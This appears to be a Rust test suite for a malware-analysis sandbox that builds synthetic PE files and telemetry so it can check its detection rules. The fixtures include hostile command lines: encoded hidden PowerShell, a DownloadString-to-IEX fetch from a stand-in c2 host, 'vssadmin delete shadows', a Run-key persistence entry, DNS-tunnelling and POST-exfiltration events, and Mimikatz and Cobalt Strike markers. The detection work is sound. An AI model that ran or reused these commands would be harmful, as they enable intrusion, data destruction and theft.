        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes()); // x64
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes()); // 1 section
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes()); // optional hdr size
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes()); // PE32+
        pe[0x98 + 68..0x98 + 70].copy_from_slice(&3u16.to_le_bytes()); // CUI

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".text");
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let meta = inspect_pe_bytes(&pe);
        assert!(meta.is_pe);
        assert_eq!(meta.arch, "x64 (64-bit)");
        assert_eq!(meta.subsystem, "Windows CUI (Console)");
        assert_eq!(meta.sections.len(), 1);
        assert!(meta.sections[0].executable);
        assert!(!meta.sections[0].writable);
    }

    #[test]
    fn behavioral_rules_flag_powershell_and_persistence() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand AAAA",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Evil = C:\Temp\a.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Public\Temp\drop.dll",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2.bad.example",
                TelemetrySource::HostNetworkSink,
            ),
        ];

        let report = analyze_telemetry("case-1", &"a".repeat(64), b"MZ-test", &events);
        assert!(report.risk_score >= 80);
        assert_eq!(report.findings.len(), 4);
        assert_eq!(report.iocs.domains, vec!["c2.bad.example".to_string()]);
        let html = render_html_report(&report, &events);
        assert!(html.contains("T1059.001"));
    }

    #[test]
    fn extracts_ascii_utf16_urls_and_suspicious_apis() {
        let mut blob =
            b"VirtualAllocEx\0WriteProcessMemory\0https://c2.example.invalid/stage\0".to_vec();
        for ch in "CreateRemoteThread\0".encode_utf16() {
            blob.extend_from_slice(&ch.to_le_bytes());
        }
        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(
            ind.suspicious_apis
                .contains(&"WriteProcessMemory".to_string())
        );
        assert!(
            ind.suspicious_apis
                .contains(&"CreateRemoteThread".to_string())
        );
        assert!(ind.urls.iter().any(|u| u.contains("c2.example.invalid")));
    }

    #[test]
    fn finds_indicators_past_2000_preceding_strings_and_skips_crt_false_positives() {
        let mut blob = Vec::new();
        for i in 0..2200u32 {
            blob.extend_from_slice(format!("noise_str_{i:05}\0").as_bytes());
        }
        blob.extend_from_slice(b"VirtualAllocEx\0https://late.example.test/beacon\0");

        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(ind.urls.iter().any(|u| u.contains("late.example.test")));

        let mut pe = vec![0u8; 512];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe.extend_from_slice(
            b"LoadLibraryW\0GetProcAddress\0IsDebuggerPresent\0VirtualAlloc\0CreateProcessW\0https://github.com/rust-lang/rust\0",
        );

        let report = analyze_telemetry("clean-crt", &"0".repeat(64), &pe, &[]);
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-003" || f.rule_id == "KDX-STAT-004"),
            "CRT APIs and toolchain URLs should not trigger KDX-STAT-003/004: {:?}",
            report.findings
        );
    }

    #[test]
    fn parses_pe64_iat_timestamp_pdb_and_survives_malformed_rvas() {
        let mut pe = vec![0u8; 0x800];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes()); // 1 section
        pe[0x88..0x8c].copy_from_slice(&0x6743_1234u32.to_le_bytes()); // TimeDateStamp
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes()); // OptionalHeader size
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes()); // PE32+
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes()); // SizeOfHeaders
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes()); // NumberOfRvaAndSizes
        // Import Table RVA = 0x2000
        pe[0x98 + 112 + 8..0x98 + 112 + 12].copy_from_slice(&0x2000u32.to_le_bytes());
        // Debug Directory RVA = 0x2100, Size = 28
        pe[0x98 + 112 + 48..0x98 + 112 + 52].copy_from_slice(&0x2100u32.to_le_bytes());
        pe[0x98 + 112 + 52..0x98 + 112 + 56].copy_from_slice(&28u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x400u32.to_le_bytes()); // VirtualSize
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes()); // VirtualAddress
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x400u32.to_le_bytes()); // RawSize
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes()); // PointerToRawData

        // Import Descriptor at file offset 0x400 (RVA 0x2000)
        pe[0x400..0x404].copy_from_slice(&0x2030u32.to_le_bytes()); // OriginalFirstThunk
        pe[0x40c..0x410].copy_from_slice(&0x2050u32.to_le_bytes()); // Name RVA
        pe[0x410..0x414].copy_from_slice(&0x2030u32.to_le_bytes()); // FirstThunk
        pe[0x430..0x438].copy_from_slice(&0x2060u64.to_le_bytes()); // Thunk entry -> Hint/Name
        pe[0x450..0x45d].copy_from_slice(b"KERNEL32.dll\0");
        pe[0x462..0x471].copy_from_slice(b"VirtualAllocEx\0");

        // Debug Directory at file offset 0x500 (RVA 0x2100)
        pe[0x50c..0x510].copy_from_slice(&2u32.to_le_bytes()); // IMAGE_DEBUG_TYPE_CODEVIEW
        pe[0x510..0x514].copy_from_slice(&64u32.to_le_bytes());
        pe[0x518..0x51c].copy_from_slice(&0x540u32.to_le_bytes());
        pe[0x540..0x544].copy_from_slice(b"RSDS");
        let pdb = b"C:\\build\\sample.pdb\0";
        pe[0x558..0x558 + pdb.len()].copy_from_slice(pdb);

        let meta = inspect_pe_bytes(&pe);
        assert!(meta.is_pe);
        assert_eq!(meta.compile_timestamp, Some(0x6743_1234));
        assert_eq!(meta.pdb_path.as_deref(), Some("C:\\build\\sample.pdb"));
        assert_eq!(meta.imports.len(), 1);
        assert_eq!(meta.imports[0].dll, "KERNEL32.dll");
        assert_eq!(
            meta.imports[0].functions,
            vec!["VirtualAllocEx".to_string()]
        );
        assert!(meta.import_hash.is_some());
        assert_eq!(meta.import_hash.as_deref().map(str::len), Some(64));
        assert_eq!(
            meta.import_hash,
            compute_import_hash(&[PeImportDll {
                dll: "kernel32".to_string(),
                functions: vec!["virtualallocex".to_string()],
            }])
        );

        // Out-of-bounds Import RVA must never panic
        pe[0x98 + 112 + 8..0x98 + 112 + 12].copy_from_slice(&0xffff_ff00u32.to_le_bytes());
        let bad = inspect_pe_bytes(&pe);
        assert!(bad.imports.is_empty());
        assert!(bad.import_hash.is_none());
    }

    #[test]
    fn iat_cross_check_triggers_kdx_stat_003() {
        let mut pe = vec![0u8; 0x900];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 8..0x98 + 112 + 12].copy_from_slice(&0x2000u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        pe[0x400..0x404].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x40c..0x410].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x410..0x414].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x430..0x438].copy_from_slice(&0x2060u64.to_le_bytes());
        pe[0x438..0x440].copy_from_slice(&0x2080u64.to_le_bytes());
        pe[0x450..0x45d].copy_from_slice(b"KERNEL32.DLL\0");
        pe[0x462..0x471].copy_from_slice(b"VirtualAllocEx\0");
        pe[0x482..0x495].copy_from_slice(b"WriteProcessMemory\0");

        let report = analyze_telemetry("case-iat", &"b".repeat(64), &pe, &[]);
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-003"),
            "expected KDX-STAT-003 from IAT imports"
        );
        assert!(
            report
                .static_pe
                .as_ref()
                .and_then(|p| p.import_hash.as_ref())
                .is_some()
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("Import Hash"));
    }

    #[test]
    fn parses_pe64_exports_authenticode_and_high_entropy_overlay() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x96..0x98].copy_from_slice(&0x2000u16.to_le_bytes()); // DLL flag
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        // Export Directory [0] RVA = 0x2000, Size = 0x40
        pe[0x98 + 112..0x98 + 116].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 116..0x98 + 120].copy_from_slice(&0x40u32.to_le_bytes());
        // Security Directory [4] raw offset = 0x700, Size = 64
        pe[0x98 + 112 + 32..0x98 + 112 + 36].copy_from_slice(&0x700u32.to_le_bytes());
        pe[0x98 + 112 + 36..0x98 + 112 + 40].copy_from_slice(&64u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        // Export Directory at 0x400 (RVA 0x2000)
        pe[0x400 + 12..0x400 + 16].copy_from_slice(&0x2030u32.to_le_bytes()); // Name RVA
        pe[0x400 + 24..0x400 + 28].copy_from_slice(&2u32.to_le_bytes()); // NumberOfNames
        pe[0x400 + 32..0x400 + 36].copy_from_slice(&0x2040u32.to_le_bytes()); // AddressOfNames RVA
        pe[0x430..0x439].copy_from_slice(b"evil.dll\0");
        pe[0x440..0x444].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x444..0x448].copy_from_slice(&0x2070u32.to_le_bytes());
        pe[0x450..0x461].copy_from_slice(b"ReflectiveLoader\0");
        pe[0x470..0x482].copy_from_slice(b"DllRegisterServer\0");

        // Append 40 KiB high-entropy pseudo-random overlay beyond end of .rdata (0x800)
        let mut seed = 0x1234_5678_9abc_def0u64;
        for _ in 0..40_960 {
            seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1);
            pe.push((seed >> 24) as u8);
        }

        let report = analyze_telemetry("case-overlay", &"c".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.is_dll);
        assert!(meta.has_authenticode);
        assert_eq!(meta.export_dll_name.as_deref(), Some("evil.dll"));
        assert_eq!(
            meta.exports,
            vec![
                "ReflectiveLoader".to_string(),
                "DllRegisterServer".to_string()
            ]
        );
        assert_eq!(meta.overlay_bytes, 40_960);
        assert!(meta.overlay_entropy >= 7.2);
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-STAT-005"));

        let html = render_html_report(&report, &[]);
        assert!(html.contains("PE Dışa Aktarma Tablosu (EAT)"));
        assert!(html.contains("ReflectiveLoader"));
        assert!(html.contains("İmzalı"));
    }

    #[test]
    fn detects_dga_domain_and_c2_beaconing() {
        let mut events = Vec::new();
        for _ in 0..4 {
            events.push(TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "xk9q4m2p8v1z7r3a.example.invalid",
                TelemetrySource::HostNetworkSink,
            ));
        }
        events.push(TelemetryEvent::new_now(
            EventKind::DnsQuery,
            "updates.example.com",
            TelemetrySource::HostNetworkSink,
        ));

        let report = analyze_telemetry("case-net", &"d".repeat(64), b"plain", &events);
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            ids.contains(&"KDX-NET-002"),
            "expected DGA finding: {ids:?}"
        );
        assert!(
            ids.contains(&"KDX-NET-003"),
            "expected beaconing finding: {ids:?}"
        );
        let dga = report
            .findings
            .iter()
            .find(|f| f.rule_id == "KDX-NET-002")
            .unwrap();
        assert_eq!(
            dga.evidence,
            vec!["xk9q4m2p8v1z7r3a.example.invalid".to_string()]
        );
    }

    #[test]
    fn parses_rich_header_and_detects_anti_vm_evasion() {
        let mut pe = vec![0u8; 0x400];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x100u32.to_le_bytes());

        let xor_key = 0xa55a_1234u32;
        let words: [u32; 8] = [
            u32::from_le_bytes(*b"DanS"),
            0,
            0,
            0,
            (0x0105u32 << 16) | 30319u32,
            4,
            (0x0104u32 << 16) | 30319u32,
            1,
        ];
        for (i, w) in words.iter().enumerate() {
            pe[0x80 + i * 4..0x84 + i * 4].copy_from_slice(&(w ^ xor_key).to_le_bytes());
        }
        pe[0xa0..0xa4].copy_from_slice(b"Rich");
        pe[0xa4..0xa8].copy_from_slice(&xor_key.to_le_bytes());

        pe[0x100..0x104].copy_from_slice(b"PE\0\0");
        pe[0x104..0x106].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x114..0x116].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x118..0x11a].copy_from_slice(&0x020bu16.to_le_bytes());

        let sigs = b"VBoxService\0CheckRemoteDebuggerPresent\0";
        pe[0x300..0x300 + sigs.len()].copy_from_slice(sigs);

        let report = analyze_telemetry("case-rich", &"e".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.is_pe);
        assert_eq!(meta.rich_hash.as_deref().map(str::len), Some(64));
        assert_eq!(
            meta.rich_entries,
            vec![
                PeRichEntry {
                    prod_id: 0x0105,
                    build_id: 30319,
                    count: 4,
                },
                PeRichEntry {
                    prod_id: 0x0104,
                    build_id: 30319,
                    count: 1,
                },
            ]
        );
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-006"),
            "expected KDX-STAT-006 anti-VM/anti-debug finding"
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("Rich Hash"));
        assert!(html.contains("downloadArtifact"));
    }

    #[test]
    fn detects_tls_callback_packer_section_and_timestomp() {
        let mut pe = vec![0u8; 0x600];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&0x2a42_5e19u32.to_le_bytes()); // Delphi forged timestamp
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        // TLS Directory [9] at dd_base + 72 (RVA + Size)
        pe[0x98 + 112 + 72..0x98 + 112 + 76].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 112 + 76..0x98 + 112 + 80].copy_from_slice(&40u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 4].copy_from_slice(b"UPX0");
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let report = analyze_telemetry("case-anom", &"f".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.has_tls_callbacks);
        assert_eq!(meta.packer_sections, vec!["UPX0".to_string()]);
        assert!(meta.timestomp_hint.is_some());
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-007"),
            "expected KDX-STAT-007 PE anomaly finding"
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("PE Anomalileri"));
    }

    #[test]
    fn benign_crt_tls_directory_does_not_trigger_kdx_stat_007() {
        let mut pe = vec![0u8; 0x600];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&1_750_000_000u32.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 72..0x98 + 112 + 76].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 112 + 76..0x98 + 112 + 80].copy_from_slice(&40u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".text");
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let report = analyze_telemetry("case-crt-tls", &"e".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.has_tls_callbacks);
        assert_eq!(report.risk_score, 0);
        assert!(
            !report.findings.iter().any(|f| f.rule_id == "KDX-STAT-007"),
            "benign CRT TLS directory must not trigger KDX-STAT-007"
        );
    }

    #[test]
    fn decodes_powershell_utf16le_encoded_command() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
                kinedex_protocol::TelemetrySource::GuestAgent,
            ),
            // UTF-16LE base64 for "vssadmin delete shadows"
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell -enc dgBzAHMAYQBkAG0AaQBuACAAZABlAGwAZQB0AGUAIABzAGgAYQBkAG8AdwBzAA==",
                kinedex_protocol::TelemetrySource::GuestAgent,
            ),
        ];

        let report = analyze_telemetry("case-b64", &"a".repeat(64), b"plain-bytes", &events);
        assert_eq!(report.decoded_commands.len(), 2);
        assert!(
            report
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text == "IEX")
        );
        assert!(
            report
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text.contains("vssadmin delete shadows"))
        );
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-DYN-004"),
            "decoded Base64 PowerShell should trigger KDX-DYN-004"
        );
        let html = render_html_report(&report, &events);
        assert!(html.contains("vssadmin delete shadows"));
    }

    #[test]
    fn suite_correlation_boosts_on_yara_and_banshee() {
        let corr = compute_suite_correlation(
            20,
            Some(45),
            Some("medium".to_string()),
            vec!["win_injector".to_string()],
            2,
            true,
        );
        assert_eq!(corr.combined_score, 65);
        assert!(corr.sha256_verified);
        assert_eq!(corr.banshee_ioc_count, 2);
    }

    #[test]
    fn extracts_pe_version_info_from_utf16le_rsrc() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".rsrc");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x300u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x300u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x4000_0040u32.to_le_bytes());

        let mut rsrc = Vec::new();
        for (key, val) in [
            ("CompanyName", "FakeCorp Ltd"),
            ("OriginalFilename", "svchost.exe"),
            ("FileVersion", "1.2.3.4"),
        ] {
            let val_u16: Vec<u16> = val.encode_utf16().chain(std::iter::once(0)).collect();
            let key_u16: Vec<u16> = key.encode_utf16().chain(std::iter::once(0)).collect();
            let w_val_len = val_u16.len() as u16;
            rsrc.extend_from_slice(&0u16.to_le_bytes()); // wLength placeholder
            rsrc.extend_from_slice(&w_val_len.to_le_bytes());
            rsrc.extend_from_slice(&1u16.to_le_bytes()); // wType = 1 (text)
            for u in key_u16 {
                rsrc.extend_from_slice(&u.to_le_bytes());
            }
            while rsrc.len() % 4 != 0 {
                rsrc.push(0);
            }
            for u in val_u16 {
                rsrc.extend_from_slice(&u.to_le_bytes());
            }
            while rsrc.len() % 4 != 0 {
                rsrc.push(0);
            }
        }
        pe[0x400..0x400 + rsrc.len()].copy_from_slice(&rsrc);

        let meta = inspect_pe_bytes(&pe);
        let vi = meta.version_info.expect("version_info parsed");
        assert_eq!(vi.company_name.as_deref(), Some("FakeCorp Ltd"));
        assert_eq!(vi.original_filename.as_deref(), Some("svchost.exe"));
        assert_eq!(vi.file_version.as_deref(), Some("1.2.3.4"));
    }

    #[test]
    fn derives_behavioral_tags_and_kill_chain_and_keeps_clean_empty() {
        let clean = analyze_telemetry("case-clean", &"0".repeat(64), b"hello", &[]);
        assert!(clean.tags.is_empty());
        assert!(clean.kill_chain.is_empty());

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -enc SQBFAFgA",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Public\drop.dll",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2.kinedex-test.local",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let mut rep = analyze_telemetry("case-evil", &"1".repeat(64), b"plain", &events);
        assert!(rep.tags.contains(&"obfuscation".to_string()));
        assert!(rep.tags.contains(&"c2-network".to_string()));
        assert!(!rep.kill_chain.is_empty());
        rep.attach_quarantined_artifacts(vec![QuarantinedArtifact {
            file_name: "drop.dll".to_string(),
            guest_path: r"C:\Users\Public\drop.dll".to_string(),
            sha256: "2".repeat(64),
            size_bytes: 12,
            quarantine_rel_path: "artifacts/2222_drop.dll.kinedex-quarantine".to_string(),
        }]);
        assert!(rep.tags.contains(&"dropper".to_string()));
    }

    #[test]
    fn detects_dotnet_clr_obfuscator_and_malicious_ps1_script_without_pdb_fp() {
        // 1. PDB fixture must never trigger KDX-STAT-008
        let pdb_bytes = b"Microsoft C/C++ MSF 7.00\r\nDS\0invoke-expression\0downloadstring\0";
        let pdb_rep = analyze_telemetry("case-pdb", &"a".repeat(64), pdb_bytes, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());

        // 2. Malicious PowerShell script with Base64 payload + URL
        let ps1 = b"$c = New-Object Net.WebClient; $d = $c.DownloadString('http://c2.evil.test/s.ps1'); IEX $d; powershell -enc SQBFAFgA";
        let ps1_rep = analyze_telemetry("case-ps1", &"b".repeat(64), ps1, &[]);
        assert!(ps1_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-008"));
        assert!(ps1_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-004"));
        assert!(
            ps1_rep
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text == "IEX")
        );
        assert!(ps1_rep.tags.contains(&"script-or-dotnet".to_string()));

        // 3. Managed .NET CLR assembly with ConfuserEx marker
        let mut pe = vec![0u8; 0x500];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x014cu16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&1_750_000_000u32.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xe0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x010bu16.to_le_bytes());
        pe[0x98 + 92..0x98 + 96].copy_from_slice(&16u32.to_le_bytes());
        // COM Descriptor [14] at dd_base(96) + 112
        pe[0x98 + 96 + 112..0x98 + 96 + 116].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 96 + 116..0x98 + 96 + 120].copy_from_slice(&72u32.to_le_bytes());
        pe.extend_from_slice(b"\0ConfuserEx v1.0\0");

        let dotnet_rep = analyze_telemetry("case-dotnet", &"c".repeat(64), &pe, &[]);
        assert!(dotnet_rep.static_pe.as_ref().is_some_and(|p| p.is_dotnet));
        assert!(
            dotnet_rep
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-008")
        );
        let html = render_html_report(&dotnet_rep, &[]);
        assert!(html.contains(".NET CLR"));
        assert!(html.contains("@media print"));
    }

    #[test]
    fn detects_dns_tunneling_and_http_post_exfiltration_kdx_net_004() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8.tun.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "dns-qtype:TXT:cmd.tun.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http POST drop.evil.invalid/upload [ua=Agent; body=hostname=SANDBOX] (127.0.0.1:90)",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let rep = analyze_telemetry("case-exfil", &"d".repeat(64), b"plain", &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-NET-004"));
        assert!(rep.tags.contains(&"exfiltration".to_string()));
        assert!(rep.kill_chain.iter().any(|k| k.tactic == "Exfiltration"));
    }

    #[test]
    fn static_signature_scanner_detects_cobalt_and_ransom_note_without_clean_fp() {
        // Clean PE-less binary and PDB symbols must remain untouched (zero FP).
        let clean = b"Hello world benign utility version 1.0\0";
        let clean_rep = analyze_telemetry("case-clean-sig", &"0".repeat(64), clean, &[]);
        assert_eq!(clean_rep.risk_score, 0);
        assert!(clean_rep.findings.is_empty());
        assert!(clean_rep.score_breakdown.is_empty());

        let pdb = b"Microsoft C/C++ MSF 7.00\r\nDS\0ReflectiveLoader\0metsrv.dll\0";
        let pdb_rep = analyze_telemetry("case-pdb-sig", &"1".repeat(64), pdb, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());

        // Cobalt Strike + Mimikatz markers trigger KDX-STAT-009.
        let cs = b"\x4d\x5a...\0\\\\.\\pipe\\msagent_1234\0ReflectiveLoader\0gentilkiwi\0sekurlsa::logonpasswords\0";
        let cs_rep = analyze_telemetry("case-cs", &"2".repeat(64), cs, &[]);
        assert!(cs_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-009"));
        assert!(cs_rep.tags.contains(&"threat-signature".to_string()));

        // Ransomware note triggers KDX-STAT-009.
        let rnote =
            b"ATTENTION! All your files have been encrypted. Send Bitcoin via http://pay1234.onion";
        let rn_rep = analyze_telemetry("case-rnote", &"3".repeat(64), rnote, &[]);
        assert!(rn_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-009"));
